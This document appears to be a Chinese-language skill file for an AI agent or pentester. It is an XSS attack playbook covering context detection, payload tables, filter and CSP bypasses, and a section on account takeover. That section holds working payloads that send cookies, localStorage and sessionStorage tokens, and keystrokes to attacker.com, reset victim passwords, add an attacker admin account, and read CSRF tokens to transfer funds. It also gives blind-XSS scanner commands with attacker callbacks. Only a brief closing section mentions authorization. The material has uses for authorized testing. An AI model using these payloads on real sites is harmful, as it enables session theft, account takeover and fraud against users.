---
name: xss-playbook
description: "XSS 实战手册：按输出上下文选 payload，绕过过滤和 CSP，从弹窗到真正接管账号。含六种上下文的判定方法、对应 payload 表、CSP 绕过、cookie/token 窃取链、自动化工具参数、判定树和常见坑。"
version: 1.0.0
license: MIT
---

> **sec-skills / playbooks** — 上下文判错，payload 全废。先判位置，再选弹。

# XSS — 操作手册

## 用在哪

用户输入被原样输出到页面。目标不是弹窗，是**拿到能用的东西**（cookie/token/操作权限）。

**不适用**：纯 API 返回 JSON 且前端不用 `innerHTML` 渲染——这种要测 JSON 注入或前端框架的 `dangerouslySetInnerHTML`。

## 0. 前置

```bash
# 建测试环境
mkdir -p xss/{payloads,evidence}
# 起个接收端（自己的服务器）
# 简单版：python3 -m http.server 8080
```

需要：一个能回显的参数、一个你会话里的 cookie/token。

## 1. 找输出点

三类型，测试方法不同：

### 1.1 反射型（最快验证）

输入直接出现在响应里：

```bash
curl -s "https://t/search?q=MARKER123" | grep -o ".\{0,50\}MARKER123.\{0,50\}"
```

看 `MARKER123` 前后是什么字符，就知道上下文（见第 2 节）。

### 1.2 存储型（影响最大）

输入存库，在另一个页面展示：

```
1. 提交带标记的内容：q=MARKER123
2. 打开通常会展示它的页面（列表页/详情页/后台审核页）
3. 搜 MARKER123
```

存储型常见位置：用户名、个人简介、评论、工单、文件名、地址、日志查看页。

**后台触发**是重点：提交时用 `MARKER123`，然后让管理员/自己换个账号去看后台，能搜到就是存储型 + 后台可见。

### 1.3 DOM 型（服务端看不到）

payload 不进响应，前端 JS 处理。测法：

```javascript
// 浏览器控制台，搜索危险 sink
// 在页面执行后看哪些参数被用了
location.hash / location.search / document.referrer / window.name
```

危险 sink 清单（在这些地方出现用户输入 = 有戏）：

```javascript
innerHTML / outerHTML / insertAdjacentHTML
document.write / document.writeln
eval / Function / setTimeout(string) / setInterval(string)
element.src / element.href / element.action（javascript: 协议）
jQuery: .html() / .append() / $() / .attr('href')
Vue: v-html
React: dangerouslySetInnerHTML
Angular: bypassSecurityTrustHtml
```

快速探测：在 URL 里塞 `<img src=x onerror=alert(1)>`，看是否触发。

## 2. 判上下文（关键一步）

拿到 `MARKER123` 前后各 50 字符，对照下表：

| 响应里长这样 | 上下文 | 闭合方式 |
|---|---|---|
| `>MARKER123<` | HTML 文本 | 直接 `<script>` 或 `<img>` |
| `value="MARKER123"` | 双引号属性 | `">` 闭合 |
| `value='MARKER123'` | 单引号属性 | `'>` 闭合 |
| `value=MARKER123` | 无引号属性 | 空格 + 事件 |
| `<script>var x="MARKER123"</script>` | JS 字符串 | `";alert(1);//` |
| `<script>var x='MARKER123'</script>` | JS 单引号 | `';alert(1);//` |
| `<a href="MARKER123">` | URL 属性 | `javascript:` |
| `<style>...MARKER123...</style>` | CSS | `</style><script>` |
| `<!-- MARKER123 -->` | 注释 | `-->` 闭合 |

## 3. 按上下文构造

### HTML 文本上下文

```html
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<details open ontoggle=alert(1)>
<iframe srcdoc="<script>alert(1)</script>">
```

优先级：`<img onerror>` 最稳（不依赖 script 标签被过滤）。

### 双引号属性

```html
"><script>alert(1)</script>
"><img src=x onerror=alert(1)>
" autofocus onfocus=alert(1) x="
" onmouseover="alert(1)
```

### 单引号属性

```html
'><script>alert(1)</script>
' onmouseover='alert(1)
```

### 无引号属性

```html
x onmouseover=alert(1)
x autofocus onfocus=alert(1)
```

### JS 字符串（最需要小心）

```javascript
// 双引号字符串里
";alert(1);//
";alert(1);var x="

// 单引号字符串里
';alert(1);//
';alert(1);var x='

// 模板字符串（反引号）
${alert(1)}

// 如果是 JSON 里
<script>var data = {"x":"MARKER123"}</script>
// 注入："}</script><script>alert(1)</script>
```

**注意**：JS 字符串里 `<` 可能被转义成 `\u003c`，先看响应确认。

### URL 属性（href/src）

```html
javascript:alert(1)
javascript:alert(document.domain)
data:text/html,<script>alert(1)</script>
```

### CSS 上下文

```html
</style><script>alert(1)</script>
</style><img src=x onerror=alert(1)>
```

## 4. 绕过过滤

按顺序试，命中即停：

### 关键字被过滤

```html
<!-- script 被过滤 -->
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>

<!-- alert 被过滤 -->
<img src=x onerror=confirm(1)>
<img src=x onerror=prompt(1)>
<img src=x onerror=eval(atob('YWxlcnQoMSk='))>
<img src=x onerror=top['al'+'ert'](1)>

<!-- on* 被过滤 -->
<svg><script>alert(1)</script></svg>
<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>
```

### 括号/引号被过滤

```html
<img src=x onerror=alert`1`>
<img src=x onerror=alert&lpar;1&rpar;>
<svg onload=alert(1)>
```

### 空格被过滤

```html
<img/src=x/onerror=alert(1)>
<img	src=x	onerror=alert(1)>   <!-- tab -->
<img
src=x
onerror=alert(1)>
```

### 大小写/编码

```html
<IMG SRC=x ONERROR=alert(1)>
<img src=x onerror=&#97;lert(1)>
<img src=x onerror=eval('\x61lert(1)')>
```

### 长度限制

```html
<script src=//attacker.com/x.js></script>   <!-- 短，但需外链 -->
<svg/onload=alert(1)>                       <!-- 21 字符 -->
```

## 5. 绕过 CSP

先看 CSP 头：

```bash
curl -sI https://t/ | grep -i content-security-policy
```

| CSP 内容 | 能否绕 |
|---|---|
| 没 CSP | 直接打 |
| `script-src 'self'` | 找同源 JSONP / 上传点 / `angular.js` |
| `script-src 'unsafe-inline'` | 直接打内联 |
| `script-src 'nonce-xxx'` | 找 nonce 是否复用、能否注入到带 nonce 的标签 |
| `script-src *.googleapis.com` | 用 JSONP 回调 |
| `default-src *` | 基本等于没有 |

常见绕过：

```html
<!-- 同源 JSONP -->
<script src="/api/jsonp?callback=alert(1)//"></script>

<!-- 同源上传的 JS -->
<script src="/uploads/evil.js"></script>

<!-- Angular 沙箱逃逸（如果有 angular） -->
<div ng-app ng-csp><div ng-click="$event.view.alert(1)">x</div></div>

<!-- base-uri 没限制时劫持相对路径 -->
<base href="//attacker.com/">
```

CSP 报告模式（`Content-Security-Policy-Report-Only`）等于没开。

## 6. 实战利用（从弹窗到接管）

弹窗只是证明存在。真正有价值的是：

### 6.1 窃取 cookie

```html
<script>new Image().src="https://attacker.com/c?"+document.cookie</script>
<img src=x onerror="fetch('https://attacker.com/c?c='+encodeURIComponent(document.cookie))">
```

**前提**：cookie 没有 `HttpOnly`。有 `HttpOnly` 就偷不到，改走 6.2。

检查：
```bash
curl -sI https://t/login | grep -i set-cookie
# 有 HttpOnly 就不能用 document.cookie
```

### 6.2 窃取 token（localStorage/sessionStorage）

现在多数应用把 JWT 放 localStorage，`HttpOnly` 对 localStorage 无效：

```html
<script>
fetch('https://attacker.com/t',{method:'POST',body:JSON.stringify({
  ls:Object.assign({},localStorage),
  ss:Object.assign({},sessionStorage)
})})
</script>
```

这个比偷 cookie 更狠，因为能直接拿 bearer token 重放。

### 6.3 以受害者身份操作

```html
<!-- 改密码 -->
<script>
fetch('/api/user/password',{method:'POST',credentials:'include',
  headers:{'Content-Type':'application/json'},
  body:JSON.stringify({old:'',new:'hacked123'})})
</script>

<!-- 加管理员 -->
<script>
fetch('/api/admin/add',{method:'POST',credentials:'include',
  headers:{'Content-Type':'application/json'},
  body:JSON.stringify({user:'attacker',role:'admin'})})
</script>
```

这需要先知道接口（recon 阶段拿到的 API 路径）。

### 6.4 键盘记录（存储型 XSS 在后台）

```html
<script>
document.onkeypress=e=>{new Image().src='https://attacker.com/k?'+e.key}
</script>
```

### 6.5 XSS + CSRF 组合

如果目标有 CSRF token 但 XSS 在同域，可以直接读 token 再发请求：

```html
<script>
fetch('/api/csrf').then(r=>r.text()).then(t=>{
  fetch('/api/transfer',{method:'POST',credentials:'include',
    headers:{'X-CSRF-Token':t,'Content-Type':'application/json'},
    body:JSON.stringify({to:'attacker',amount:1000})})
})
</script>
```

## 7. 自动化

手工确认一个点之后，批量找其他的：

```bash
# dalfox：快速扫多个 URL
cat urls.txt | dalfox pipe --blind https://attacker.com/x --worker 20

# 带 cookie 和自定义 header
dalfox url "https://t/search?q=1" \
  -H "Cookie: session=xxx" \
  --blind https://attacker.com/x

# XSStrike：带上下文分析
python3 xsstrike.py -u "https://t/search?q=1" --crawl
```

**盲打 XSS**（后台触发，自己看不到）：用带回调的 payload：

```html
<script src=//attacker.com/b.js></script>
<!-- attacker.com/b.js 收到请求 = 触发成功 -->
```

或直接 `dalfox --blind`，它会在 payload 里塞回调 URL。

## 8. 判定树

```
MARKER 出现在响应里？
├─ 是 → 看上下文（第 2 节）
│        ├─ HTML 文本 → <img src=x onerror=alert(1)>
│        ├─ 属性 → 闭合引号
│        ├─ JS 字符串 → 闭合引号+分号
│        └─ URL → javascript:
└─ 否 → DOM 型？
         ├─ 是 → 控制台测 sink（innerHTML/eval）
         └─ 否 → 可能在别处展示（存储型），去列表/后台找

payload 被过滤？
├─ 是 → 第 4 节，换标签/换事件/编码
└─ 否 → 有 CSP？
         ├─ 是 → 第 5 节
         └─ 否 → 直接利用（第 6 节）
```

## 9. 常见坑

| 现象 | 原因 | 处理 |
|---|---|---|
| `<script>` 不执行 | 被过滤或 CSP | 换 `<img onerror>` |
| 弹窗弹了但 cookie 是空的 | HttpOnly | 改偷 localStorage token |
| 存储型提交后自己看不到 | 在后台展示 | 用另一个账号/让管理员触发 |
| payload 里 `<` 变成 `\u003c` | JSON 转义 | 用 `\u003c` 或闭合 JSON |
| 浏览器弹了但 curl 看不到 | DOM 型 | 必须用浏览器测 |
| 长度限制 | 输入框 maxlength | 改前端 maxlength 或直接发请求 |
| 只对特定浏览器生效 | 解析差异 | 用 polyglot payload |
| 盲打没回调 | 出网被封 | 用 DNS 外带或同域回调 |

## 10. 收尾

报告要素：

1. **请求**：完整 URL/表单，含所有参数
2. **payload**：单独一行，复制即用
3. **触发条件**：谁打开哪个页面就触发（自己/管理员/所有访客）
4. **证据**：弹窗截图，或回调服务器日志（IP/时间/UA）
5. **影响**：能偷到什么（cookie 有没有 HttpOnly、localStorage 里有什么）、能做什么操作

影响描述：

> 搜索页 `q` 参数存在反射型 XSS（HTML 文本上下文，`<img src=x onerror>` 未被过滤）。该站 session cookie 未设 HttpOnly，攻击者可构造链接诱导受害者点击，窃取会话后以受害者身份操作。若受害者是管理员，可进一步接管后台。

## 边界

- 盲打 XSS 的回调只收必要信息（UA/时间），不收集受害者真实数据
- 存储型 payload 测完立刻删除，别留着影响其他用户
- 需要管理员触发的场景，先确认授权范围允许社工/钓鱼手法
